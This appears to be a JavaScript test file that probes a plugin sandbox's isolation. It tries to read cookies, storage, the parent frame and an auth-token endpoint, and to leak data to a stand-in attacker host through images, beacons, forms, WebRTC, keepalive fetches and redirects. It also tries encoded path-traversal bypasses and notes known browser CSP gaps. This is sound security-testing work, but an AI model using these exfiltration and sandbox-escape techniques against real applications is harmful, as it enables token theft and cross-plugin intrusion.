/** Proben im Rahmen: jede meldet Text; Geheimnisse der Host-Seite tragen „GEHEIM“. */
import { lib } from './lib.js';

const APP = 'http://localhost:18980';
const EVIL = 'http://127.0.0.1:18981';
const id = location.pathname.split('/')[2];
const base = `/plugins/${id}`;
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const limit = (p, ms = 3000) => Promise.race([p, wait(ms).then(() => 'zeitablauf')]);
const image = (src) => new Promise((r) => {
  const i = new Image();
  i.onload = () => r('geladen');
  i.onerror = () => r('fehler');
  i.src = src;
});

const PROBES = {
  lesen: {
    cookie: () => document.cookie || 'leer',
    cookieSetzen: () => ((document.cookie = 'untergeschoben=1; path=/'), 'versucht'),
    localStorage: () => localStorage.getItem('marke'),
    indexedDB: () => new Promise((ok, no) => {
      const r = indexedDB.open('marke');
      r.onerror = () => no(r.error);
      r.onsuccess = () => {
        try {
          const g = r.result.transaction('s').objectStore('s').get('k');
          g.onsuccess = () => ok(g.result);
        } catch (e) {
          no(e);
        }
      };
    }),
    caches: async () => (await caches.keys(), 'erreichbar'),
    eltern: () => parent.document.title,
    elternSpeicher: () => parent.localStorage.getItem('marke'),
    api: async () => (await fetch('/api/v1/auth/token', { credentials: 'include' })).text(),
    serviceWorker: async () => (await navigator.serviceWorker.register('klassisch.js'), 'registriert'),
    ursprung: () => self.origin,
  },
  laden: {
    klassisch: () => window.klassisch === true,
    modul: () => lib,
    dynamisch: async () => (await import('./dyn.js')).dyn,
    stil: () => document.getElementById('stil').offsetWidth,
    schrift: async () => (await document.fonts.load('12px Probe')).length,
    bild: () => image('bild.png'),
    blobBild: async () => image(URL.createObjectURL(await (await fetch('bild.png')).blob())),
    inlineSkript: () => window.inline === true,
    evalSkript: () => (0, eval)('1+1'),
    dienst: async () => (await fetch(`${base}/api/echo`, { headers: { Authorization: 'Bearer T' } })).text(),
    port: () => new Promise((ok) => {
      addEventListener('message', (e) => {
        if (e.data !== 'port') return;
        e.ports[0].onmessage = (m) => ok(m.data);
        e.ports[0].postMessage('x');
      });
      parent.postMessage('hallo', '*');
    }),
  },
  abfluss: {
    bild: () => image(`${EVIL}/leck-bild`),
    css: () => ((document.body.style.backgroundImage = `url(${EVIL}/leck-css)`), 'versucht'),
    fetch: async () => (await fetch(`${EVIL}/leck-fetch`, { mode: 'no-cors' })).type,
    beacon: () => String(navigator.sendBeacon(`${EVIL}/leck-beacon`, 'x')),
    skript: () => new Promise((r) => {
      const s = Object.assign(document.createElement('script'), { src: `${EVIL}/leck-skript`, onload: () => r('geladen'), onerror: () => r('fehler') });
      document.head.append(s);
    }),
    vorabruf: () => (document.head.append(Object.assign(document.createElement('link'), { rel: 'prefetch', href: `${EVIL}/leck-vorabruf` })), 'versucht'),
    rahmen: () => (document.body.append(Object.assign(document.createElement('iframe'), { src: `${EVIL}/leck-rahmen` })), 'versucht'),
    fenster: () => String(window.open(`${EVIL}/leck-fenster`)),
    andererDienst: () => image('/plugins/andere/api/leck-nachbar'),
    apiBild: () => image('/api/leck-api'),
    webrtc: async () => {
      const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:18982' }] });
      pc.createDataChannel('x');
      await pc.setLocalDescription(await pc.createOffer());
      await wait(1500);
      return pc.iceGatheringState;
    },
    formular: async () => {
      const f = Object.assign(document.createElement('form'), { action: `${EVIL}/leck-formular`, method: 'post', target: 'ziel' });
      const z = Object.assign(document.createElement('iframe'), { name: 'ziel' });
      document.body.append(z, f);
      f.submit();
      await wait(300);
      return 'versucht';
    },
  },
  // Bestehen die CSP, weil der Browser den Pfad unverändert vergleicht; erst ein Server, der dekodiert, landet beim Nachbarn
  kodiert: {
    schraegstrich: async () => (await fetch(`${base}/1.0.0/..%2f..%2fandere/api/leck-kodiert-a`)).status,
    rueckstrich: async () => (await fetch(`${base}/1.0.0/..%5c..%5candere/api/leck-kodiert-b`)).status,
    doppelt: async () => (await fetch(`${base}/1.0.0//leck-kodiert-c`)).status,
    anfang: async () => (await fetch(`/%70lugins/${id}/1.0.0/..%2f..%2fandere/api/leck-kodiert-d`)).status,
  },
  umleitung: {
    nachbar: async () => (await fetch(`${base}/api/x?umleitung=/plugins/andere/api/leck-umleitung`)).status,
    // ohne CORS, sonst scheitert schon die Umleitung an `*` mit Zugangsdaten
    api: async () => (await fetch(`${base}/api/x?umleitung=/api/leck-umleitung`, { credentials: 'include', mode: 'no-cors' })).type,
    fremd: async () => (await fetch(`${base}/api/x?umleitung=${EVIL}/leck-umleitung`)).status,
  },
  rueckleitung: {
    api: async () => (await fetch(`${EVIL}/x?umleitung=${APP}/api/leck-rueck`, { credentials: 'include', mode: 'no-cors' })).type,
    nachbar: async () => (await fetch(`${EVIL}/x?umleitung=${APP}/plugins/andere/api/leck-rueck`)).status,
  },
  fremderHost: { fetch: async () => (await fetch(`${EVIL}/leck-freigabe`)).status },
  // Eigene Gruppe: Firefox 141 prüft `connect-src` hier nicht
  keepalive: {
    lesen: async () => (await fetch(`${EVIL}/leck-keepalive`, { mode: 'no-cors', keepalive: true })).type,
    senden: async () => (await fetch(`${EVIL}/leck-keepalive-post`, { mode: 'no-cors', keepalive: true, method: 'POST', body: 'x' })).type,
  },
  neuesFenster: {
    // Der Test klickt wirklich, ein Skriptklick gälte als Pop-up
    link: () => (document.body.prepend(Object.assign(document.createElement('a'), { id: 'fremd', href: `${EVIL}/leck-link`, target: '_blank', textContent: 'fremd' })), 'bereit'),
  },
  vorverbinden: {
    preconnect: async () => {
      document.head.append(Object.assign(document.createElement('link'), { rel: 'preconnect', href: EVIL }));
      await wait(1500);
      return 'versucht';
    },
  },
  // Danach ist das Dokument weg, deshalb je für sich
  navigation: { selbst: () => ((location.href = `${EVIL}/leck-navigation`), 'versucht') },
  nachbar: { dienst: () => ((location.href = '/plugins/andere/api/leck-navigation'), 'versucht') },
  oberstes: { oben: () => ((top.location.href = `${EVIL}/leck-oben`), 'versucht') },
  download: {
    blob: () => {
      const a = Object.assign(document.createElement('a'), { download: 'auswertung.pdf', href: URL.createObjectURL(new Blob(['%PDF-1.4'], { type: 'application/pdf' })) });
      document.body.append(a);
      a.click();
      return 'versucht';
    },
  },
};

const out = {};
for (const [name, probe] of Object.entries(PROBES[new URLSearchParams(location.search).get('proben')] ?? {})) {
  try {
    out[name] = await limit(Promise.resolve(probe()));
  } catch (e) {
    out[name] = `gesperrt: ${e?.name ?? e}`;
  }
}
const pre = document.getElementById('ergebnis');
pre.textContent = JSON.stringify(out);
pre.dataset.fertig = '1';
